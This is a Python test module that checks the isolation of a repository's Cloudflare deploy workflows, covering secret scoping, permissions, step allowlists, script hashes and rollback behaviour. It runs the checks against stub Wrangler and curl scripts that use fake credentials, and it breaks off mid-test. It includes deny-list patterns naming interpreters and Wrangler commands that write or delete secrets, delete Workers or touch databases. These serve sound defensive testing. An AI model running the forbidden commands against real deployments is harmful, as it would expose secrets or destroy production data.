"""Table-driven isolation tests for the Cloudflare deploy workflows (R07 of the marketing website plan).

Two GitHub environments hold Cloudflare credentials, each for one workflow (the ENVIRONMENTS table):
  docs-prod       docs-deploy.yml       CLOUDFLARE_API_TOKEN, CLOUDFLARE_ACCOUNT_ID (DD.5)
  marketing-prod  marketing-deploy.yml  MARKETING_CF_API_TOKEN, MARKETING_CF_ACCOUNT_ID (MW.5)
For each row the tests assert, on every file under .github/workflows/ and .github/actions/ read with the
line reader of scripts/test_ci_cache_workflows.py (standard library only):
  T1 its environment name and its secret names occur in its own workflow only, and its secrets only as
     `<Wrangler's name>: ${{ secrets.<own name> }}` in the env of its deploy jobs' token step, once each;
     no other workflow declares any environment;
  T2 its workflow's on: is exactly workflow_dispatch, with permissions: {} at the top, a permissions block
     in every job, the top-level keys name, on, permissions, concurrency and jobs only, and no write
     permission (marketing-deploy.yml: actions: read in scan-output only);
  T3 exactly its deploy jobs declare the environment, as a literal, with the exact deploy condition;
  T4 each deploy job's steps are exactly the allowlist: docs-deploy.yml's through
     scripts/test_docs_deploy_isolation.py (rule 6), marketing-deploy.yml's here: the sparse checkout of
     the workflow's own commit, setup-node, `npm ci --ignore-scripts` of the locked Wrangler tree with the
     public registry and no user npmrc, the download of this run's artefact, the inline checks, and one
     token step, each inline script equal to its reviewed SHA-256, with no interpreter, npm script or
     repository path besides the locked Wrangler binary, no GITHUB_ENV or GITHUB_PATH, and GITHUB_OUTPUT
     only in deploy-production's token step.
marketing-deploy.yml in addition: no D1, secret-writing or delete command of Wrangler anywhere (a database
is never rolled back automatically, MW-D25), the job graph and conditions of AR 11.6 as amended
(check-production failing starts rollback-production), WRANGLER_SEND_METRICS=false wherever the token is,
pinned actions, no expression in a run: script, checkouts without credentials.
The token steps themselves run with a stub Wrangler and a stub curl (bash 5 and jq, as on the runner):
automatic rollback when the new version fails and the version served before was healthy against the
applied schema; no rollback target otherwise; an explicit first deployment with nothing to roll back to;
refusals before any deploy; a rollback that does not take or comes back unhealthy fails; no secret value
or account id is printed and no D1 command is ever run.
Each rule has violating fixtures (mutations of the committed files) that must fail.
"""
import hashlib
import io
import json
import os
import re
import subprocess
import tarfile
import tempfile
import unittest
from pathlib import Path

import test_ci_cache_workflows as reader
import test_docs_deploy_isolation as docs

ROOT = Path(__file__).resolve().parent.parent
GITHUB = ROOT / '.github'
MARKETING = 'marketing-deploy.yml'
CONDITION = ("github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main' "
             "&& github.repository == 'Lord-Lava/hookrelay'")
ENVIRONMENTS = {
    'docs-prod': {
        'workflow': docs.DEPLOY,
        'secrets': {'CLOUDFLARE_API_TOKEN': 'CLOUDFLARE_API_TOKEN', 'CLOUDFLARE_ACCOUNT_ID': 'CLOUDFLARE_ACCOUNT_ID'},
        'deploy_jobs': {'deploy-preview': CONDITION, 'deploy-production': CONDITION},
        # Each secret in the env of two steps of each deploy job (the first-deploy check and the deploy).
        'uses_per_job': 2,
    },
    'marketing-prod': {
        'workflow': MARKETING,
        # Own secret name -> Wrangler's variable name it is mapped to in the token step.
        'secrets': {'MARKETING_CF_API_TOKEN': 'CLOUDFLARE_API_TOKEN', 'MARKETING_CF_ACCOUNT_ID': 'CLOUDFLARE_ACCOUNT_ID'},
        'deploy_jobs': {
            'deploy-preview': CONDITION,
            'deploy-production': CONDITION + " && needs.guard.outputs.production == 'true'",
            'rollback-production': ("always() && github.ref == 'refs/heads/main' && github.repository == 'Lord-Lava/hookrelay' "
                                    "&& needs.deploy-production.result == 'success' && needs.check-production.result == 'failure'"),
        },
        'uses_per_job': 1,
    },
}

# ==================== marketing-deploy.yml's step allowlist ====================

WRANGLER_LINE = 'wrangler="$GITHUB_WORKSPACE/marketing-site/deploy/node_modules/.bin/wrangler"'
CHECKOUT = {'ref': '${{ github.sha }}', 'sparse-checkout': 'marketing-site/deploy', 'sparse-checkout-cone-mode': 'false',
            'persist-credentials': 'false'}
SETUP_NODE = {'node-version-file': 'marketing-site/deploy/.nvmrc', 'package-manager-cache': 'false'}
INSTALL = {'name': 'Install the locked Wrangler without lifecycle scripts', 'working-directory': 'marketing-site/deploy',
           'run': 'npm ci --ignore-scripts --registry=https://registry.npmjs.org/', 'env': {'NPM_CONFIG_USERCONFIG': '/dev/null'}}
DOWNLOAD = {'name': 'marketing-deploy', 'path': '${{ runner.temp }}/marketing-deploy'}
TOKEN_ENV = {'CLOUDFLARE_API_TOKEN': '${{ secrets.MARKETING_CF_API_TOKEN }}',
             'CLOUDFLARE_ACCOUNT_ID': '${{ secrets.MARKETING_CF_ACCOUNT_ID }}', 'WRANGLER_SEND_METRICS': "'false'"}
UNPACK_NAME = "Check the artefact's SHA-256, unpack it into an empty directory and refuse anything unexpected"
UNPACK_ENV = {'ARTEFACT_SHA256': '${{ needs.build.outputs.artefact_sha256 }}'}
# Job -> its steps: (kind, name, fields beyond name, env) for inline steps; the reviewed SHA-256 of each
# inline script is in SCRIPT_SHA256. A change to a script needs its new hash here, in the same review.
INLINE_STEPS = {
    'deploy-preview': [
        (UNPACK_NAME, {}, UNPACK_ENV),
        ('Fill in the preview database id and check the preview configuration', {},
         {'D1_DATABASE_ID': '${{ vars.MARKETING_PREVIEW_D1_DATABASE_ID }}', 'PREVIEW_ORIGIN': '${{ needs.guard.outputs.preview_origin }}'}),
        ('Read the serving version, require the secret names and deploy the preview Worker', {},
         {**TOKEN_ENV, 'WORKER_DIR': '${{ runner.temp }}/marketing-worker', 'SITE_SHA': '${{ needs.guard.outputs.site_sha }}',
          'ORIGIN': '${{ needs.guard.outputs.preview_origin }}', 'FIRST_DEPLOYMENT': '${{ needs.guard.outputs.first_deployment }}'}),
    ],
    'deploy-production': [
        (UNPACK_NAME, {}, UNPACK_ENV),
        ('Fill in the production database id and check the production configuration', {},
         {'D1_DATABASE_ID': '${{ vars.MARKETING_PRODUCTION_D1_DATABASE_ID }}', 'PREVIEW_D1_DATABASE_ID': '${{ vars.MARKETING_PREVIEW_D1_DATABASE_ID }}'}),
        ('Record the serving version, deploy, check the health and roll back at once on a failure', {'id': 'deploy'},
         {**TOKEN_ENV, 'WORKER_DIR': '${{ runner.temp }}/marketing-worker', 'SITE_SHA': '${{ needs.guard.outputs.site_sha }}',
          'FIRST_DEPLOYMENT': '${{ needs.guard.outputs.first_deployment }}', 'HEALTH_WAIT_SECONDS': "'10'"}),
    ],
    'rollback-production': [
        ('Roll production back to the recorded version if it ran against the applied schema, then check it', {},
         {**TOKEN_ENV, 'PREVIOUS_VERSION': '${{ needs.deploy-production.outputs.previous_version }}',
          'ROLLBACK_TARGET': '${{ needs.deploy-production.outputs.rollback_target }}',
          'DEPLOYED_VERSION': '${{ needs.deploy-production.outputs.deployed_version }}',
          'ORIGIN': '${{ needs.deploy-production.outputs.production_origin }}', 'SITE_SHA': '${{ needs.guard.outputs.site_sha }}',
          'HEALTH_WAIT_SECONDS': "'10'"}),
    ],
}
SCRIPT_SHA256 = {
    ('deploy-preview', 5): '36d84f0eaa245fed7244bb99e5c69afe31a498b9e0a60d4b9602c4122d1c9570',
    ('deploy-preview', 6): 'e5cea9c22aa16dd49f1612f707a95a3f0fbaa42d6ab95e47b9ab317b275b59a8',
    ('deploy-preview', 7): '2bee875d173911726a7e7b0c52885339126b71a100c84691af73dd5742c3047e',
    ('deploy-production', 5): 'd5a5506f63635637a495c9c391dc4796acb714e50ab061eb959329b11b51aeff',
    ('deploy-production', 6): 'f4067be078bc4803d9e5ec7cfec9519f104a56699cfa8f55d73513f8c74d84fd',
    ('deploy-production', 7): '7e0d83cf8acb7987e4a47212cf0b6336441a6dc270c8df61eecd0c21b5db3ac9',
    ('rollback-production', 4): '10b05783107a47c6fc04e4fc19c9d90a6000845fe304be18faee0b8343d56498',
}
DEPLOY_JOB_KEYS = {'needs', 'if', 'runs-on', 'timeout-minutes', 'environment', 'permissions', 'steps', 'outputs'}
# An inline step of a deploy job may run the shell's tools (and the token step the locked Wrangler), never
# an interpreter, a package manager, an npm script or a repository path.
INTERPRETER = re.compile(r'\b(?:node|npm|npx|pnpm|yarn|corepack|python3?|perl|ruby|bash|sh|zsh|deno|bun|eval|source|exec)\b'
                         r'|\./|scripts/|\$GITHUB_WORKSPACE|marketing-site/|\bgit\b|\bgh\b|docker')
# Wrangler commands the marketing workflow may never run: D1 (migrations and data are the maintainer's,
# MW-D25), anything that writes or deletes secrets, deletes a Worker, or changes a route or domain.
FORBIDDEN_WRANGLER = re.compile(r'\b(?:d1|secret\s+(?:put|delete|bulk)|versions\s+secret|delete|kv|r2|queues|domains?|route|login|logout)\b')
MARKETING_JOBS = ['guard', 'gates', 'build', 'deploy-preview', 'check-preview', 'deploy-production', 'check-production',
                  'rollback-production', 'scan-output']
NEEDS = {
    'gates': {'guard'}, 'build': {'guard', 'gates'}, 'deploy-preview': {'guard', 'build'},
    'check-preview': {'guard', 'build', 'deploy-preview'}, 'deploy-production': {'guard', 'build', 'check-preview'},
    'check-production': {'guard', 'build', 'deploy-production'},
    'rollback-production': {'guard', 'build', 'deploy-production', 'check-production'},
}
CHECKOUT_REFS = {'${{ github.sha }}', '${{ needs.guard.outputs.site_sha }}'}


def sha256(text):
    return hashlib.sha256(text.encode('utf-8')).hexdigest()


def workflows_of(texts):
    return {name: reader.Workflow(GITHUB / 'workflows' / name, text)
            for name, text in texts.items() if name.endswith(('.yml', '.yaml')) and not name.startswith('actions/')}


def step_text(step):
    return '\n'.join([step.run, json.dumps(step.maps, sort_keys=True), json.dumps(step.fields, sort_keys=True)])


def table_problems(texts):
    """T1 to T3 for every row of ENVIRONMENTS, over every workflow and action text."""
    problems = []
    workflows = workflows_of(texts)
    owners = {row['workflow']: environment for environment, row in ENVIRONMENTS.items()}
    for environment, row in ENVIRONMENTS.items():
        own = row['workflow']
        workflow = workflows.get(own)
        if workflow is None:
            problems.append(f'{own} is missing')
            continue
        # T1: names only in their own workflow
        for name, text in texts.items():
            if name == own:
                continue
            # The two exact lines that map marketing-prod's secrets to Wrangler's names (R07) name no
            # docs-prod secret; scripts/test_docs_deploy_isolation.py tolerates nothing else either.
            exceptions = docs.PROTECTED_LINE_EXCEPTIONS.get(name, set())
            rest = '\n'.join(line for line in text.splitlines() if line not in exceptions)
            for string in (environment, *row['secrets']):
                if string in rest:
                    problems.append(f'{name}: names {string}, which only {own} may ({environment})')
        # T1: the secrets only in the token steps' env, once per deploy job, mapped to Wrangler's name
        expected = sorted(f'secrets.{secret}' for secret in row['secrets'] for _ in row['deploy_jobs']
                          for _ in range(row['uses_per_job']))
        if environment == 'marketing-prod':
            found = sorted(docs.raw_secret_expressions(texts[own]))
            if found != expected:
                problems.append(f'{own}: the secrets context is used outside the token steps: {found}')
            for job in workflow.jobs.values():
                for number, step in enumerate(job.steps, start=1):
                    used = docs.uses_secrets(step_text(step))
                    is_token = job.name in row['deploy_jobs'] and step is job.steps[-1]
                    if used and not is_token:
                        problems.append(f'{own}: {job.name}: step {number} uses a secret outside the token step')
                    if is_token:
                        for secret, wrangler_name in row['secrets'].items():
                            if step.maps['env'].get(wrangler_name) != '${{ secrets.%s }}' % secret:
                                problems.append(f'{own}: {job.name}: {wrangler_name} is not mapped from secrets.{secret}')
        # T2: triggers and permissions
        if workflow.triggers != {'workflow_dispatch'}:
            problems.append(f'{own}: on: is {sorted(workflow.triggers)}, expected exactly workflow_dispatch')
        if workflow.permissions != {'(scalar)': '{}'}:
            problems.append(f'{own}: the top-level permissions are not {{}}')
        top_level = [match.group(1) for line in texts[own].splitlines() if (match := re.match(r'([A-Za-z0-9_-]+):', line))]
        if top_level != ['name', 'on', 'permissions', 'concurrency', 'jobs']:
            problems.append(f'{own}: top-level keys {top_level}, expected exactly name, on, permissions, concurrency and jobs')
        # T3: the environment's jobs
        declaring = {job.name: job.fields.get('environment') for job in workflow.jobs.values() if 'environment' in job.fields}
        if set(declaring) != set(row['deploy_jobs']):
            problems.append(f'{own}: the jobs with an environment are {sorted(declaring)}, expected {sorted(row["deploy_jobs"])}')
        for job_name, condition in row['deploy_jobs'].items():
            job = workflow.jobs.get(job_name)
            if job is None:
                problems.append(f'{own}: the deploy job {job_name} is missing')
                continue
            if job.fields.get('environment') != environment:
                problems.append(f'{own}: {job_name} environment is not the literal {environment}')
            if job.condition != condition:
                problems.append(f'{own}: {job_name} if: is not exactly the deploy condition')
    # T1: no other workflow declares an environment, and none in an expression or object form
    for name, workflow in workflows.items():
        for job in workflow.jobs.values():
            if 'environment' not in job.fields:
                continue
            value = job.fields['environment']
            if value == '' or value.startswith('{') or '${{' in value:
                problems.append(f'{name}: {job.name}: environment is not a literal name')
            elif owners.get(name) != value:
                problems.append(f'{name}: {job.name}: environment {value} outside its own workflow')
    return problems


def marketing_problems(texts):
    """T2 permissions and T4 for marketing-deploy.yml, and its own rules."""
    problems = []
    workflow = workflows_of(texts).get(MARKETING)
    if workflow is None:
        return [f'{MARKETING} is missing']
    code = '\n'.join(docs.code_lines(texts[MARKETING]))
    if list(workflow.jobs) != MARKETING_JOBS:
        problems.append(f'{MARKETING}: the jobs are {list(workflow.jobs)}, expected {MARKETING_JOBS}')
    for job in workflow.jobs.values():
        if '    permissions:' not in job.lines or not job.permissions:
            problems.append(f'{MARKETING}: {job.name} has no permissions block')
        allowed = {'contents': 'read', 'actions': 'read'} if job.name == 'scan-output' else {'contents': 'read'}
        if job.permissions and job.permissions != allowed:
            problems.append(f'{MARKETING}: {job.name} has permissions {job.permissions}, expected exactly {allowed}')
        if 'continue-on-error' in job.fields:
            problems.append(f'{MARKETING}: {job.name}: continue-on-error on the job')
        if job.name in NEEDS and set(job.needs) != NEEDS[job.name]:
            problems.append(f'{MARKETING}: {job.name} needs {sorted(job.needs)}, expected {sorted(NEEDS[job.name])}')
        for number, step in enumerate(job.steps, start=1):
            options = step.maps['with']
            if '${{' in step.run:
                problems.append(f'{MARKETING}: {job.name}: an expression inside run: (pass values through env)')
            if re.search(r'\$\{\{[^}]*\binputs\b', step.run, re.I):
                problems.append(f'{MARKETING}: {job.name}: an inputs expression inside run:')
            if 'continue-on-error' in step.fields:
                problems.append(f'{MARKETING}: {job.name}: continue-on-error on a step')
            if docs.GIT_CHECKOUT.search(step.run):
                problems.append(f'{MARKETING}: {job.name}: a git command that changes the checkout')
            if step.uses.lower().startswith('actions/checkout@'):
                if options.get('persist-credentials') != 'false':
                    problems.append(f'{MARKETING}: {job.name}: a checkout without persist-credentials: false')
                if options.get('ref') not in CHECKOUT_REFS or 'repository' in options:
                    problems.append(f'{MARKETING}: {job.name}: a checkout of {options.get("ref")}')
            if step.uses.lower().startswith('actions/download-artifact@') and {'run-id', 'github-token', 'repository'} & set(options):
                problems.append(f'{MARKETING}: {job.name}: a download step reads another run or repository')
            if 'CLOUDFLARE_' in step_text(step) and not (job.name in ENVIRONMENTS['marketing-prod']['deploy_jobs'] and step is job.steps[-1]):
                problems.append(f'{MARKETING}: {job.name}: step {number} names a Cloudflare variable outside a token step')
            if 'CLOUDFLARE_API_TOKEN' in step.maps['env'] and step.maps['env'].get('WRANGLER_SEND_METRICS') != "'false'":
                problems.append(f'{MARKETING}: {job.name}: the token step does not set WRANGLER_SEND_METRICS to false')
    # Wrangler commands and Cloudflare API calls
    for line in code.splitlines():
        command = re.search(r'(?:"\$wrangler"|\brun_wrangler)\s+(.*)', line)
        if command and FORBIDDEN_WRANGLER.match(command.group(1)):
            problems.append(f'{MARKETING}: a forbidden Wrangler command: {command.group(1)[:40]}')
        if re.search(r'\bwrangler\s+(?:d1|secret\s+put)', line) or 'api.cloudflare.com' in line:
            problems.append(f'{MARKETING}: a D1, secret-writing or Cloudflare API command')
    gates = workflow.jobs.get('gates')
    if gates is None or gates.fields.get('uses') != './.github/workflows/marketing-site-gates.yml' or 'secrets' in gates.fields \
            or 'with' in gates.fields:
        problems.append(f'{MARKETING}: gates does not call marketing-site-gates.yml without secrets')
    for job_name in INLINE_STEPS:
        job = workflow.jobs.get(job_name)
        if job is not None:
            problems.extend(deploy_job_problems(job))
    # Pinned actions (rule 10 of the docs test)
    for line in docs.code_lines(texts[MARKETING]):
        match = re.fullmatch(r'\s*(?:- )?uses: (\S+)', line)
        if match and not match.group(1).startswith('./') and not docs.PINNED.fullmatch(match.group(1)):
            problems.append(f'{MARKETING}: {match.group(1)} is not pinned by a full commit SHA')
        if match and match.group(1).startswith('./') and line.startswith('      '):
            problems.append(f'{MARKETING}: a local action {match.group(1)} in a step')
    for marker in ('github.event.pull_request', 'github.head_ref', 'pull_request_target'):
        if marker in code.lower():
            problems.append(f'{MARKETING}: refers to {marker}')
    return problems


def deploy_job_problems(job):
    """T4 for one marketing-prod job."""
    label = f'{MARKETING}: {job.name}'
    problems = []
    extra = set(job.fields) - DEPLOY_JOB_KEYS
    if extra:
        problems.append(f'{label}: job keys {sorted(extra)} outside the allowlist')
    if job.fields.get('runs-on') != 'ubuntu-24.04':
        problems.append(f'{label}: runs-on is not ubuntu-24.04 (a GitHub-hosted runner)')
    for key, value in job.fields.items():
        if key not in ('if', 'outputs') and '${{' in value:
            problems.append(f'{label}: an expression in the job field {key}')
    inline = INLINE_STEPS[job.name]
    with_download = job.name != 'rollback-production'
    expected = 3 + (1 if with_download else 0) + len(inline)
    if len(job.steps) != expected:
        return problems + [f'{label}: {len(job.steps)} steps, the allowlist has exactly {expected}']
    checkout, setup, install = job.steps[:3]
    rest = job.steps[3:]

    def expect(step, number, uses, with_):
        if not step.uses.startswith(f'{uses}@') or step.run or step.maps['with'] != with_ or step.maps['env'] \
                or set(step.fields) - {'uses', 'with'}:
            problems.append(f'{label}: step {number} is not exactly {uses} with {with_}')

    expect(checkout, 1, 'actions/checkout', CHECKOUT)
    expect(setup, 2, 'actions/setup-node', SETUP_NODE)
    if install.uses or install.fields.get('name') != INSTALL['name'] or install.run != INSTALL['run'] \
            or install.fields.get('working-directory') != INSTALL['working-directory'] or install.maps['env'] != INSTALL['env'] \
            or install.maps['with'] or set(install.fields) - {'name', 'working-directory'}:
        problems.append(f'{label}: step 3 is not exactly {INSTALL["run"]} in marketing-site/deploy with NPM_CONFIG_USERCONFIG=/dev/null')
    if with_download:
        expect(rest[0], 4, 'actions/download-artifact', DOWNLOAD)
        rest = rest[1:]
    first = len(job.steps) - len(inline) + 1
    for offset, (step, (name, fields, env)) in enumerate(zip(rest, inline)):
        number = first + offset
        token = offset == len(inline) - 1
        if step.uses or step.maps['with'] or step.fields.get('name') != name or {k: v for k, v in step.fields.items() if k != 'name'} != fields:
            problems.append(f'{label}: step {number} is not the inline step "{name}" with exactly {fields or "no other field"}')
        if step.maps['env'] != env:
            problems.append(f'{label}: step {number} env is not exactly {sorted(env)} with their values')
        script = step.run
        if token:
            if script.count(WRANGLER_LINE) != 1:
                problems.append(f'{label}: step {number} does not run exactly the locked Wrangler of marketing-site/deploy')
            script = script.replace(WRANGLER_LINE, '')
        found = INTERPRETER.search(script)
        if found:
            problems.append(f'{label}: step {number} runs an interpreter, an npm script or a repository path: {found.group(0)}')
        if sha256(step.run) != SCRIPT_SHA256.get((job.name, number)):
            problems.append(f'{label}: step {number} is not exactly the reviewed script (SHA-256 {sha256(step.run)})')
        for name_ in ('GITHUB_ENV', 'GITHUB_PATH'):
            if name_ in step.run:
                problems.append(f'{label}: step {number} uses {name_}, which would pass state to a later step')
        if 'GITHUB_OUTPUT' in step.run and not (job.name == 'deploy-production' and token):
            problems.append(f'{label}: step {number} writes GITHUB_OUTPUT')
    return problems


def problems_of(texts):
    canonical = [problem for name, text in texts.items() if name == MARKETING for problem in docs.canonical_problems(name, text)]
    return canonical + table_problems(texts) + marketing_problems(texts)


def committed_texts():
    return docs.committed_texts()


def mutated(file, old, new, count=1):
    texts = committed_texts()
    assert texts[file].count(old) >= count, f'{file} lacks {old!r}'
    texts[file] = texts[file].replace(old, new, count)
    return texts


def token_step(job):
    return reader.load(MARKETING).jobs[job].steps[-1]


# ==================== the stub Cloudflare side of the token steps ====================

OLD = '11111111-1111-4111-8111-111111111111'
NEW = '22222222-2222-4222-8222-222222222222'
FAKE_TOKEN = 'fake-api-token-value-0123456789abcdefABCDEF'
FAKE_ACCOUNT = 'f0e1d2c3b4a5968778695a4b3c2d1e0f'
HEALTH = {
    'ok': '{"status":"ok","schemaCurrent":true,"maintenance":false}',
    'schema': '{"status":"unavailable","schemaCurrent":false,"maintenance":false}',
    'maintenance': '{"status":"unavailable","schemaCurrent":true,"maintenance":true}',
}
# Wrangler: answers from the state directory (serving version, secret names) and logs every call.
STUB_WRANGLER = r'''#!/usr/bin/env bash
printf 'wrangler %s\n' "$*" >> "$STUB_LOG"
state=$STUB_STATE
case "$1 $2" in
  "deployments status")
    case "${STUB_STATUS:-normal}" in
      error) echo "A request to the Cloudflare API (/accounts/$CLOUDFLARE_ACCOUNT_ID/workers/scripts/x/deployments) failed. Authentication error [code: 10000]" >&2; exit 1 ;;
      garbage) echo 'not json'; exit 0 ;;
    esac
    serving=$(cat "$state/serving")
    if [ "$serving" = none ]; then
      echo "A request to the Cloudflare API (/accounts/$CLOUDFLARE_ACCOUNT_ID/workers/scripts/x/deployments) failed." >&2
      echo "  This Worker does not exist on your account. [code: 10007]" >&2
      exit 1
    fi
    printf '{"id":"d","author_email":"maintainer@example.invalid","versions":[{"version_id":"%s","percentage":100}]}\n' "$serving" ;;
  "secret list")
    [ "${STUB_SECRET_LIST:-ok}" = ok ] || { echo "listing failed for $CLOUDFLARE_ACCOUNT_ID" >&2; exit 1; }
    names=$(cat "$state/secrets")
    printf '['; first=1
    for name in $names; do [ $first = 1 ] || printf ','; first=0; printf '{"name":"%s","type":"secret_text"}' "$name"; done
    printf ']\n' ;;
  "deploy --config")
    echo "Uploaded marketing; token $CLOUDFLARE_API_TOKEN must never be printed" > /dev/null
    if [ "${STUB_DEPLOY:-ok}" = fail-before ]; then echo 'deploy failed' >&2; exit 1; fi
    if [ "${STUB_DEPLOY:-ok}" = fail-auth ]; then
      # What Wrangler prints after an authentication error: its whoami, with account names, ids and the e-mail.
      echo "X [ERROR] A request to the Cloudflare API (/accounts/$CLOUDFLARE_ACCOUNT_ID/workers/scripts/marketing) failed."
      echo "  Authentication error [code: 10000]"
      echo "Getting User settings..."
      echo "You are logged in with an API Token, associated with the email maintainer@example.invalid."
      echo "| Account Name | Account ID |"
      echo "| maintainer@example.invalid's Account | $CLOUDFLARE_ACCOUNT_ID |"
      exit 1
    fi
    echo "$STUB_NEW_VERSION" > "$state/serving"
    if [ -n "${STUB_SECRETS_AFTER_DEPLOY:-}" ]; then echo "$STUB_SECRETS_AFTER_DEPLOY" > "$state/secrets"; fi
    echo "Current Version ID: $STUB_NEW_VERSION"
    if [ "${STUB_DEPLOY:-ok}" = fail-after ]; then echo 'trigger update failed' >&2; exit 1; fi ;;
  rollback*)
    [ "${STUB_ROLLBACK:-ok}" = noop ] || echo "$2" > "$state/serving"
    echo "Your current deployment has 1 version(s): created by maintainer@example.invalid"
    echo "Worker Version $2 has been deployed to 100% of traffic." ;;
  *) echo "unexpected wrangler call: $*" >&2; exit 99 ;;
esac
'''
# curl: the health body of whatever version serves (STUB_HEALTH_<version id with dashes as underscores>).
STUB_CURL = r'''#!/usr/bin/env bash
printf 'curl %s\n' "$*" >> "$STUB_LOG"
serving=$(cat "$STUB_STATE/serving")
[ "$serving" = none ] && exit 7
# STUB_CURL_FAILURES: so many network failures first (a transient outage).
failures=$(cat "$STUB_STATE/curl-failures" 2>/dev/null || echo "${STUB_CURL_FAILURES:-0}")
if [ "$failures" -gt 0 ]; then echo $((failures - 1)) > "$STUB_STATE/curl-failures"; exit 7; fi
echo 0 > "$STUB_STATE/curl-failures"
var="STUB_HEALTH_${serving//-/_}"
health=${!var:-down}
# A comma-separated sequence answers one item per request (propagation), then its last item.
case "$health" in
  *,*)
    used=$(cat "$STUB_STATE/curl-used-$serving" 2>/dev/null || echo 0)
    IFS=, read -r -a items <<<"$health"
    index=$(( used < ${#items[@]} ? used : ${#items[@]} - 1 ))
    health=${items[$index]}
    echo $((used + 1)) > "$STUB_STATE/curl-used-$serving" ;;
esac
case "$health" in
  ok) printf '%s' '{"status":"ok","schemaCurrent":true,"maintenance":false}' ;;
  schema) printf '%s' '{"status":"unavailable","schemaCurrent":false,"maintenance":false}' ;;
  maintenance) printf '%s' '{"status":"unavailable","schemaCurrent":true,"maintenance":true}' ;;
  *) exit 7 ;;
esac
'''


class StepRun:
    """One run of a token step's script with the stubs; output, exit status, calls and outputs."""

    def __init__(self, status, output, calls, outputs):
        self.status, self.output, self.calls, self.outputs = status, output, calls, outputs

    @property
    def wrangler(self):
        return [call[len('wrangler '):] for call in self.calls if call.startswith('wrangler ')]


class TokenStepHarness:

    def __init__(self, test):
        self.directory = tempfile.TemporaryDirectory()
        test.addCleanup(self.directory.cleanup)
        self.root = Path(self.directory.name)
        self.bin = self.root / 'bin'
        self.bin.mkdir()
        (self.bin / 'curl').write_text(STUB_CURL)
        (self.bin / 'curl').chmod(0o755)
        wrangler = self.root / 'workspace' / 'marketing-site' / 'deploy' / 'node_modules' / '.bin' / 'wrangler'
        wrangler.parent.mkdir(parents=True)
        wrangler.write_text(STUB_WRANGLER)
        wrangler.chmod(0o755)
        self.state = self.root / 'state'
        self.state.mkdir()
        self.worker = self.root / 'worker'
        self.worker.mkdir()

    def run(self, job, serving=OLD, secrets=(), health=None, env=None):
        (self.state / 'serving').write_text(serving + '\n')
        (self.state / 'secrets').write_text(' '.join(secrets) + '\n')
        for used in self.state.glob('curl-*'):
            used.unlink()
        origin = 'https://final.example' if job != 'deploy-preview' else 'https://marketing-preview.acct.workers.dev'
        (self.worker / 'wrangler.json').write_text(json.dumps({'name': 'marketing', 'vars': {'SITE_ORIGIN': origin}}))
        log = self.root / 'calls.log'
        log.write_text('')
        output_file = self.root / 'github-output'
        output_file.write_text('')
        variables = {
            'PATH': f'{self.bin}:{os.environ["PATH"]}', 'HOME': str(self.root), 'LANG': 'C.UTF-8',
            'GITHUB_WORKSPACE': str(self.root / 'workspace'), 'GITHUB_OUTPUT': str(output_file),
            'STUB_LOG': str(log), 'STUB_STATE': str(self.state), 'STUB_NEW_VERSION': NEW,
            'CLOUDFLARE_API_TOKEN': FAKE_TOKEN, 'CLOUDFLARE_ACCOUNT_ID': FAKE_ACCOUNT, 'WRANGLER_SEND_METRICS': 'false',
            'WORKER_DIR': str(self.worker), 'SITE_SHA': 'c' * 40, 'FIRST_DEPLOYMENT': 'none', 'HEALTH_WAIT_SECONDS': '0',
            'ORIGIN': origin, 'PREVIOUS_VERSION': OLD, 'ROLLBACK_TARGET': OLD, 'DEPLOYED_VERSION': NEW,
        }
        for version, state in (health or {}).items():
            variables[f'STUB_HEALTH_{version.replace("-", "_")}'] = state
        variables.update(env or {})
        result = subprocess.run(['bash', '-c', token_step(job).run], cwd=self.root, env=variables, capture_output=True,
                                text=True, timeout=60)
        outputs = dict(line.split('=', 1) for line in output_file.read_text().splitlines() if '=' in line)
        return StepRun(result.returncode, result.stdout + result.stderr, log.read_text().splitlines(), outputs)


PREVIEW_ORIGIN = 'https://marketing-preview.acct-label.workers.dev'
PREVIEW_DB = '0f1e2d3c-4b5a-4968-8776-655443322110'
PRODUCTION_DB = '11111111-2222-4333-8444-555555555555'


def rendered(environment):
    """marketing-site/worker/wrangler.template.json rendered for one environment, as scripts/wrangler-config.ts
    renders the deploy form (common keys, the environment's keys, merged vars, the origin filled in)."""
    template = json.loads((ROOT / 'marketing-site' / 'worker' / 'wrangler.template.json').read_text(encoding='utf-8'))
    common, own = template['common'], template[environment]
    config = json.loads(json.dumps({**common, **own, 'vars': {**common['vars'], **own['vars']}}))
    config['vars']['SITE_ORIGIN'] = PREVIEW_ORIGIN if environment == 'preview' else 'https://final.example'
    return config


PREVIEW_SECRETS = ('CAPTURE_KEYS', 'EMAIL_ENC_KEYS', 'EMAIL_HASH_KEYS', 'MANAGE_LINK_KEYS', 'RATE_BUCKET_KEY', 'TURNSTILE_SECRET')
MAIL_SECRETS = ('MAIL_POSTAL_ADDRESS', 'MAIL_REPLY_TO', 'MAIL_SENDER_NAME', 'PROVIDER_EVENTS_KEY', 'RESEND_API_KEY')
PRODUCTION_SECRETS = ('EMAIL_ENC_KEYS', 'EMAIL_HASH_KEYS', 'MANAGE_LINK_KEYS', 'RATE_BUCKET_KEY', *MAIL_SECRETS, 'TURNSTILE_SECRET')


class DeployIsolationTest(unittest.TestCase):

    def assertViolation(self, texts, fragment):
        problems = problems_of(texts)
        self.assertTrue(any(fragment in problem for problem in problems), f'expected "{fragment}" in {problems}')

    def assertNoSecretPrinted(self, run):
        for value in (FAKE_TOKEN, FAKE_ACCOUNT, 'maintainer@example.invalid', "Account Name"):
            self.assertNotIn(value, run.output)

    # ==================== THE COMMITTED WORKFLOWS ====================

    def test_givenCommittedWorkflows_whenChecked_thenNoViolation(self):
        self.assertEqual([], problems_of(committed_texts()))

    def test_givenTable_whenRead_thenEachEnvironmentHasItsOwnWorkflowAndDistinctSecretNames(self):
        # Then
        workflows = [row['workflow'] for row in ENVIRONMENTS.values()]
        secrets = [secret for row in ENVIRONMENTS.values() for secret in row['secrets']]
        self.assertEqual(len(workflows), len(set(workflows)))
        self.assertEqual(len(secrets), len(set(secrets)))
        self.assertEqual(docs.ENVIRONMENT_ALLOWLIST, {MARKETING: {'marketing-prod'}})

    def test_givenMarketingDeployLockFile_whenRead_thenWranglerIsItsOnlyDependency(self):
        # Given
        package = json.loads((ROOT / 'marketing-site' / 'deploy' / 'package.json').read_text(encoding='utf-8'))
        lock = json.loads((ROOT / 'marketing-site' / 'deploy' / 'package-lock.json').read_text(encoding='utf-8'))

        # Then
        self.assertEqual(['wrangler'], list(package['dependencies']))
